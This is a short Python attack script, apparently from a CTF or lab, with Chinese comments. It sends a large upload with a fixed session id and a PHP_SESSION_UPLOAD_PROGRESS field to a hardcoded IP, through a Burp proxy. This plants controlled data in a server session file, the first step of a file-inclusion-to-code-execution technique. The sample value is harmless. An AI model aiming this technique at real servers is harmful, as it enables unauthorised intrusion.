import requests

url = "http://8.217.104.21:4000/index.php"

# 固定 session id，方便你在服务器上找 sess_<id>
cookies = {
    "PHPSESSID": "aaaabbbbccccdddd"
}

# 关键字段：名字必须是 PHP_SESSION_UPLOAD_PROGRESS
data = {
    "PHP_SESSION_UPLOAD_PROGRESS": "mytest"
}

# 构造一个稍微大一点的文件，确保有进度
files = {
    "file": ("mytest.txt", b"A" * 3_000_000)
}

# 关键：配置 Burp 代理
proxies = {
    "http": "http://127.0.0.1:8080",
    "https": "http://127.0.0.1:8080",
}


print("[*] sending upload request...")
# while True:
r = requests.post(
    url,
    data=data,
    files=files,
    cookies=cookies,
    timeout=30,
    proxies=proxies, 
    verify=False
)
